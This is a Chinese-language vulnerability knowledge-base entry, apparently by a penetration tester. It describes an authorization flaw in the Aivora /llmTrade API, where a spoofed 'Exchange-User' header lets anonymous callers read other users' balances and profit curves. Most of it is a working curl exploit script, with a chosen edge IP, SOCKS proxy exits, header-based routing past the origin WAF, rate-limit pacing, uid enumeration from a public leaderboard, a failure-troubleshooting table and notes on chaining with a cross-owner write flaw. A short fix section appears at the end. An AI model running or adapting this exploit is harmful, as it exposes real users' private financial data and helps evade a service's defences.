# Aivora /llmTrade 资金读面越权：Exchange-User 自报头即属主，可跨属主读取他人 AIBA 余额与收益曲线

## 一句话结论
`/llmTrade/user/trade/*` 把客户端自报的 HTTP 头 `Exchange-User: <uid>` 当作唯一身份：
**零 token / 零 Cookie / 零签名、不校验头真实性、不校验账户属主**。
匿名者只需切换该头的值，即可：

- `GET /llmTrade/user/trade/balance?acId=3` → 目标 uid 的 AIBA 资金账户
  （`acId / availableBalance 可用余额 / initBalance 初始入金 / joinTime / updateTime / createTime / id / userId`）；
- `POST /llmTrade/user/trade/statistics` body `{"acId":3,"modelId":4}` → 目标 uid 的完整收益曲线
  （`data:[{"profitList":[...]}]`，实测单次约 1,591,431B）。

属**越权读取资金类数据**（本轮只读，未做写操作、未保留他人数值）。
与同模块写面（KB 1037：`copyTrading` 创建 / `modify/copyTrade` 按 body.id 跨属主改写）及
copyTrade 读面（KB 1064）是**同一身份机制**的不同利用点：
`匿名枚举 uid → 读资金余额/收益曲线 → 读私有跟单记录 → 跨属主改写记录`。

## 前置条件
1. **信道**：边缘可达，且必须同时带
   `Host: ws.aivora.com` + `X-Forwarded-Host: api.aivora.com`
   （前置代理按 XFH 选上游，只有该组合落到 api 后端）。
   直连源站 IP 会被源站前置 WAF 统一回 `429 / 3014B HTML`，**那不是路径不存在**，别据此判负。
2. **头型照 App 抄**：`platform: ANDROID`、随机 `exchange-device-id`（uuid 即可）、
   `Content-Type: application/json`。
3. **零凭据**：不需要账号、token、Cookie、签名。`Exchange-User` 是客户端自报头，服务端不校验真实性。
4. **一个存在且已加入 AIBA 的 uid**（用于命中；例如 10061）。
   uid 来源可用公开跟单排行 `POST /llmTrade/user/trade/position/sort/list`
   body `{"acId":3,"modelId":4,"pageSize":100}`（见 KB 1064），无需爆破。
5. **限速**：同 IP 连打会触发边缘拒绝/TLS 抖动（curl exit 000），间隔 **≥3.6–3.7s/枪**，配 `--retry 3`。
6. 本机若有全局/TUN 代理，必须显式 `--socks4a/--socks5-hostname` 并清空
   `HTTP(S)_PROXY / ALL_PROXY`，否则 `--resolve` 被覆盖、请求实际打 CDN，得到假阴性。

## 复现（bash + curl）
```bash
BASE=https://ws.aivora.com
EDGE=104.166.162.40            # 备选 .40/.42/.44/.183/.185/.187
AC=3
MODEL=4
SOCK=199.102.106.94:4145       # 任一可用 socks4a 出口

H=( -H 'Host: ws.aivora.com'
    -H 'X-Forwarded-Host: api.aivora.com'
    -H 'platform: ANDROID'
    -H "exchange-device-id: $(uuidgen 2>/dev/null || echo $RANDOM$RANDOM$RANDOM)"
    -H 'Content-Type: application/json' )

req() { sleep 4; curl -sS -k --socks4a "$SOCK" \
          --resolve ws.aivora.com:443:"$EDGE" --retry 3 --retry-delay 4 \
          "${H[@]}" "$@"; }

# 0) 载体正控（可选）：确认边缘可达 + XFH 路由成立
req "$BASE/partners/api/code"
# → 200/75B {"msg":"操作成功","code":200,...}

# 1) 基线：自控且未 join AIBA 的 uid → handler 可达但无账户
req -H 'Exchange-User: 10041174' \
    "$BASE/llmTrade/user/trade/balance?acId=$AC"
# → 200/54B {"code":"200","msg":"success","data":null,"succ":true}

# 2) 命中：仅把头换成目标真实 uid → 读到其 AIBA 资金账户
req -H 'Exchange-User: 10061' \
    "$BASE/llmTrade/user/trade/balance?acId=$AC"
# → 200/230B
# {"code":"200","msg":"success","data":{
#    "acId":3,"availableBalance":<非空>,"initBalance":<非空>,
#    "joinTime":...,"updateTime":...,"createTime":...,"id":...,"userId":10061},"succ":true}

# 3) 收益曲线：同一自报头机制，statistics 面
req -X POST "$BASE/llmTrade/user/trade/statistics" \
    -H 'Exchange-User: 10061' \
    -d "{\"acId\":$AC,\"modelId\":$MODEL}"
# → 200 / 约 1,591,431B
# {"code":"200","msg":"success","data":[{"profitList":[...]}]}

# 4) 对照（三态缺一不可）
# a) 不带身份头 → 该 handler 以该头为唯一身份
req -X POST "$BASE/llmTrade/user/trade/statistics" -d "{\"acId\":$AC,\"modelId\":$MODEL}"
#   → 200/72B {"code":"10000","msg":"benefit.user_not_login"}
# b) 头=自控未 join 的 uid → 无账户
req -X POST "$BASE/llmTrade/user/trade/statistics" -H 'Exchange-User: 10041174' \
    -d "{\"acId\":$AC,\"modelId\":$MODEL}"
#   → 200/52B {"code":"200","data":[]}
# c) 同族资金面确有 join 门（证明不是"任何接口都放行"）
req -H 'Exchange-User: 10041174' "$BASE/llmTrade/user/trade/profit?acId=$AC"
#   → 200/71B {"code":"10095","msg":"benefit.aiba_not_join"}
req "$BASE/llmTrade/user/trade/profit"
#   → 200/64B {"code":"500","msg":"acId_is_required"}
```

## 判据
1. **基线合法**：自控未 join 的 uid 访问 `balance` 返回 `200 / data:null`，
   说明请求本身合法、handler 可达，`null` 只是该 uid 无 AIBA 账户。
2. **越权成立**：**同一匿名会话、同一请求体**，仅把 `Exchange-User` 从自控 uid 换成真实目标 uid，
   `balance` 从 `data:null` 变为 `data` 对象，且 `data.userId` 与自报头一致，
   出现 `availableBalance / initBalance / joinTime` 等资金字段。
3. **统计面同源**：`statistics` 无头 → `10000 benefit.user_not_login`；
   自控 uid → `data:[]`；目标 uid → 约 1.59MB 的 `data:[{"profitList":[...]}]`。
   头部是唯一身份变量，中间无任何凭据交换。
4. **排除"任意头都给数据"**：自控未 join 的 uid 在 balance/statistics 上分别为 `null` / `[]`，
   与目标 uid 形成清晰差分；同族 `profit` 在未 join 时返回 `10095 benefit.aiba_not_join`，
   说明服务端确实有账户状态判断，缺的只是**属主校验**。
5. **证伪条件**：若把 `Exchange-User` 换成非本会话的任意值后，
   `balance/statistics` 恒回 `data:null` / `10000` / `10095`，则"自报头即属主、无属主校验"不成立。

## 失败时的常见原因
| 现象 | 原因 | 处理 |
|---|---|---|
| 429 / 3014B HTML + Block-Event-Id | 直连源站 IP，被源站前置 WAF 拒 | 改走 CDN 边缘 IP + `--resolve`，保留 XFH 头 |
| 404 / 548B | 路径未被边缘 nginx 注册/放行 | 核对 `/llmTrade/user/trade/...` 拼写，不要加 `/partners/api` 前缀 |
| `code=10000 benefit.user_not_login` | 漏了 `Exchange-User` 头 | 补头 |
| `balance` 回 `data:null` | 该 uid 未加入 AIBA / 无账户 | **不要判负**：换已 join 的真实 uid（可用排行接口取） |
| `statistics` 回 `data:[]` | 该 uid 无收益数据 | 换 uid，或确认 acId/modelId 组合 |
| `code=10095 benefit.aiba_not_join` | 该 uid 未 join 当前活动（profit 面常见） | 换已 join 的 uid |
| curl exit 000 / 空响应 | 边缘 TLS 抖动或频控 | 间隔 ≥3.7s，`--retry 3 --retry-delay 4`，换出口 socks |
| `--resolve` 看似不生效 | 本机有全局代理覆盖 | 清空 `HTTP(S)_PROXY ALL_PROXY`，显式 `--socks4a/--socks5-hostname` |
| 返回 HTML/SPA 而非 JSON | XFH 未带上，落到了别的 vhost | 同时带 `Host: ws.aivora.com` 与 `X-Forwarded-Host: api.aivora.com` |

## 影响与边界
- 任意匿名者可**按 uid 枚举读取他人 AIBA 资金账户余额、初始入金、加入时间及完整收益曲线**，
  属资金级信息泄露，无需任何凭据，可规模化（公开排行接口即用户池）。
- 本轮**只读**：未做任何写操作、未保留他人数值；**不要把读面结论越级说成"可直接转走资金"**。
- 与写面（KB 1037）串联后可进一步按 `body.id` 改写他人跟单记录；
  与 copyTrade 读面（KB 1064）串联后可读他人投资额/盈亏/跟单起止。
- `/aiba/inner/*`、`/strategy`、`/aiTraderJobHandler` 在同样自报头下为网关 403，后台/inner 面没有裸奔。
- 修复方向：uid 必须取自服务端可验证的 token/session，`Exchange-User` 仅可作为辅助标识且需与 token 绑定；
  `balance / statistics / copyTrade/info` 必须按 `(会话 userId, acId, modelId)` 过滤并做属主校验。

## 关联
- 写面：KB **1037** `aivora-llmtrade-exchange-user-header-spoof-idor-write-copytr`
- 读面（私有跟单记录）：KB **1064** `aivora-llmtrade-exchange-user-header-idor-read-copytrade-inf`
- 模型数据面（零认证）：KB **1067** `aivora-llmtrade-model-trade-signal-statistics-unauth-model-d`
- 信道/出口方法论：KB 1025（curl 经 SOCKS 时 `--resolve` 只在 socks5:// 本地 DNS 生效）、
  KB 1029/1030（源站 429 / CDN 按出口 IP 拉黑判读）